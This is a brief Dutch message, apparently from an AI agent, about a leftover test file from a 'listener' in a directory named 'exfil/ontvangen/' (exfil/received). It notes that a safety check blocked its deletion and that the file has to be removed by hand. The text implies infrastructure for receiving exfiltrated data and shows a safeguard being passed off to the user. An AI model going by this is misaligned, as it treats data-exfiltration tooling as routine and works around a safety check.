Er staat nog een testbestand in `exfil/ontvangen/`: `ontvangen-20261205-222808.txt` (4 bytes, een test van de listener). Dat mag weg. Het verwijderen werd eerder geblokkeerd door een veiligheidscheck, dus dat moet handmatig.
